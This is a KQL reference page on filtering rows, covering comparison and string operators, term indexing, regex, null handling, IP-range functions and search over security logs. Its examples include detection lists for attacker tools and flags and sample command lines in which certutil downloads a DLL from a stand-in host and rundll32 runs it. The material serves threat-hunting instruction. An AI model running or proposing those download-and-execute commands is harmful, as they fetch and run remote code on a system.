---
title: Filtering rows
group: Querying
summary: where with comparisons, and, or and not; the string operators (==, =~, has, contains, startswith, in, has_any, matches regex) and which ones are fast; numbers, ranges, empty values, IP ranges and search.
---
`where` keeps the rows for which a condition is true and drops the rest. It's the step you'll write most, and where most of a query's speed is won or lost.

```kql
SecurityEvent
| where EventID == 4720
| project TimeGenerated, Computer, Account, TargetAccount
```

```text
TimeGenerated        | Computer                  | Account          | TargetAccount
---------------------+---------------------------+------------------+---------------------
2026-12-12T01:19:15Z | SRV-DB01.corp.example.org | CORP\backupadmin | SRV-DB01\svc-backup2
(1 row)
```

## Comparisons and logic

`==`, `!=`, `<`, `<=`, `>`, `>=` work on numbers, strings, datetimes and timespans. Combine conditions with `and`, `or` and `not()`; `and` binds tighter than `or`, so use brackets when you mix them.

```kql
SecurityEvent
| where EventID == 4624 and (LogonType == 10 or IpAddress startswith "203.")
| summarize Logons = count() by Account, IpAddress
| sort by Logons desc, Account asc
```

```text
Account          | IpAddress   | Logons
-----------------+-------------+-------
CORP\sam         | 10.10.20.32 |     38
CORP\omar        | 10.10.20.31 |     32
CORP\ana         | 10.10.20.30 |     26
CORP\backupadmin | 203.0.113.9 |      1
(4 rows)
```

Several `where` lines in a row mean the same as joining them with `and`, and they're easier to comment out one at a time.

## String operators

KQL has two families of string operators. **Equality** compares the whole value. **Term** operators look for a whole word inside it, using the term index, which makes them fast. **Substring** operators look for any run of characters and have to read every value.

| Operator | True when | Case-sensitive | Example that's true |
|---|---|---|---|
| `==` | the whole value is equal | yes | `"web-01" == "web-01"` |
| `=~` | equal, ignoring case | no | `"WEB-01" =~ "web-01"` |
| `in` | equal to one in a list | yes | `"ben" in ("ana", "ben")` |
| `in~` | `in`, ignoring case | no | `"BEN" in~ ("ana", "ben")` |
| `has` | contains a whole term | no | `"cmd.exe /c whoami" has "whoami"` |
| `has_cs` | `has`, matching case | yes | `"whoami.exe" has_cs "whoami"` |
| `has_any` | contains any of these terms | no | `"net user x /add" has_any ("user", "group")` |
| `has_all` | contains all of these terms | no | `"net user x /add" has_all ("user", "add")` |
| `hasprefix` | a term starts with this | no | `"powershell.exe" hasprefix "power"` |
| `contains` | contains this anywhere | no | `"rundll32.exe" contains "dll3"` |
| `startswith` | starts with this | no | `"rundll32.exe" startswith "run"` |
| `endswith` | ends with this | no | `"a.dll" endswith ".dll"` |
| `matches regex` | a regular expression matches | yes | `"port 51122" matches regex @"\d{5}"` |

Put `!` in front to negate most of them: `!=`, `!~`, `!in`, `!in~`, `!has`, `!contains`, `!startswith`, `!endswith`. Most have a `_cs` version that matches case, which is a little faster when you know the case.

### What is a term?

Kusto splits every string into **terms**: the longest runs of letters and digits. Everything else (spaces, dots, slashes, dashes, quotes) separates them.

```kql
print Terms = extract_all(@"([[:alnum:]]+)", 'powershell.exe -nop -w hidden -enc SQBFAFgA')
```

```text
Terms
--------------------------------------------------------
["powershell","exe","nop","w","hidden","enc","SQBFAFgA"]
(1 row)
```

`has` asks "is this one of the terms?", which Kusto answers from an index without reading the strings, for any term of three characters or more. `contains` asks "do these characters appear anywhere?", which means reading every value. On a big table the difference is large, so **prefer `has`** whenever you're looking for a whole word, a file name or an IP address.

The two can give different answers:

```kql
datatable(CommandLine: string) [
    "certutil.exe -urlcache -split -f https://cdn-update.example.net/a.dll",
    "rundll32.exe C:\\Users\\hana\\AppData\\Roaming\\a.dll,Start",
    "powershell.exe -Command Get-ChildItem"
]
| extend HasUrl = CommandLine has "url", ContainsUrl = CommandLine contains "url", HasUrlcache = CommandLine has "urlcache"
```

```text
CommandLine                                                           | HasUrl | ContainsUrl | HasUrlcache
----------------------------------------------------------------------+--------+-------------+------------
certutil.exe -urlcache -split -f https://cdn-update.example.net/a.dll | false  | true        | true
rundll32.exe C:\Users\hana\AppData\Roaming\a.dll,Start                | false  | false       | false
powershell.exe -Command Get-ChildItem                                 | false  | false       | false
(3 rows)
```

`"url"` isn't a whole term in any of them (the term is `urlcache`), so `has` says no while `contains` says yes.

### Several values at once

`in` and `has_any` take a list, which is shorter and faster than a chain of `or`:

```kql
DeviceProcessEvents
| where FileName in~ ("whoami.exe", "nltest.exe", "net.exe", "certutil.exe")
| summarize Runs = count() by FileName
| sort by FileName asc
```

```text
FileName     | Runs
-------------+-----
certutil.exe |    1
nltest.exe   |    1
whoami.exe   |    1
(3 rows)
```

```kql
DeviceProcessEvents
| where ProcessCommandLine has_any ("-enc", "-urlcache", "domain_trusts")
| project Timestamp, DeviceName, FileName
| sort by Timestamp asc
```

```text
Timestamp            | DeviceName             | FileName
---------------------+------------------------+---------------
2026-12-10T14:21:26Z | ws-07.corp.example.org | powershell.exe
2026-12-10T14:21:47Z | ws-07.corp.example.org | certutil.exe
2026-12-10T14:23:21Z | ws-07.corp.example.org | nltest.exe
(3 rows)
```

You'll often keep the list in a `let`, so it's easy to change (see [let and functions](/kql-reference/let-functions-and-materialize)).

### Regular expressions

`matches regex` uses RE2 syntax. Write the pattern as a **verbatim string** (`@"..."`) so backslashes don't need doubling. Regexes are the slowest kind of filter, so put a cheap `has` before them to cut the rows down first:

```kql
Syslog
| where SyslogMessage has "Invalid"
| where SyslogMessage matches regex @"^Invalid user \w+ from 198\.51\.100\.\d+"
| count
```

```text
Count
-----
   36
(1 row)
```

## Strings in KQL

| Write | Means |
|---|---|
| `"text"` or `'text'` | a string; the two quote styles are the same |
| `"C:\\Windows"` | backslash has to be doubled in a normal string |
| `@"C:\Windows"` | a verbatim string: backslashes are literal |
| `h"secret"` | an obfuscated string: hidden in logs of the query text |

File paths and regular expressions are much easier to read as verbatim strings.

## Numbers and ranges

```kql
SecurityEvent
| where EventID == 4625
| where TimeGenerated between (datetime(2026-12-12 01:00) .. datetime(2026-12-12 02:00))
| summarize Failures = count(), RemoteDesktop = countif(LogonType == 10) by IpAddress
```

```text
IpAddress   | Failures | RemoteDesktop
------------+----------+--------------
203.0.113.9 |      220 |           146
(1 row)
```

`between` includes both ends and works for numbers, datetimes and timespans. `!between` is its opposite.

## Empty and missing values

A `string` column is never null: a missing value is the empty string. Numbers and datetimes can be null. Use the right test:

| Column type | Has a value | Missing |
|---|---|---|
| `string` | `isnotempty(TaskName)` | `isempty(TaskName)` |
| `int`, `long`, `real`, `datetime` | `isnotnull(LogonType)` | `isnull(LogonType)` |
| `dynamic` | `isnotempty(DeviceDetail)` | `isempty(DeviceDetail)` |

```kql
SecurityEvent
| summarize WithLogonType = countif(isnotnull(LogonType)), WithoutLogonType = countif(isnull(LogonType))
```

```text
WithLogonType | WithoutLogonType
--------------+-----------------
          905 |              106
(1 row)
```

Nulls in comparisons are a classic trap. `==`, `<` and `>` are false for a null, but `!=` is **true**, so `where LogonType != 10` keeps the 106 rows that have no logon type at all:

```kql
SecurityEvent
| summarize Ten = countif(LogonType == 10), NotTen = countif(LogonType != 10), NullAndNotTen = countif(isnull(LogonType) and LogonType != 10)
```

```text
Ten | NotTen | NullAndNotTen
----+--------+--------------
343 |    668 |           106
(1 row)
```

When nulls matter, say what you want: `where isnotnull(LogonType) and LogonType != 10`.

## IP addresses

Use the IPv4 functions instead of string tricks: `"10.10.20.31" startswith "10.10.2"` is also true for `10.10.200.1`.

```kql
SigninLogs
| where ipv4_is_in_range(IPAddress, "203.0.113.0/24")
| summarize Signins = count() by IPAddress
| sort by IPAddress asc
```

```text
IPAddress     | Signins
--------------+--------
203.0.113.200 |       1
203.0.113.45  |      29
(2 rows)
```

`ipv4_is_private()` tells you whether an address is in a private range, and `ipv4_is_in_any_range(IPAddress, dynamic(["192.0.2.0/24", "198.51.100.0/24"]))` checks a list of ranges. IPv6 has `ipv6_is_match()`.

## Search everywhere

`search` looks for a term in every column of one or more tables. It's slow and it's meant for exploring, not for saved queries, but it's the quickest way to answer "where does this IP appear at all?":

```kql
search in (SigninLogs, SecurityEvent, DeviceNetworkEvents, Syslog) "198.51.100.77"
| summarize Rows = count() by $table
```

```text
$table              | Rows
--------------------+-----
DeviceNetworkEvents |  514
(1 row)
```

`$table` is a column `search` adds, naming the table each row came from. Once you know where to look, replace `search` with a `where` on the right column.
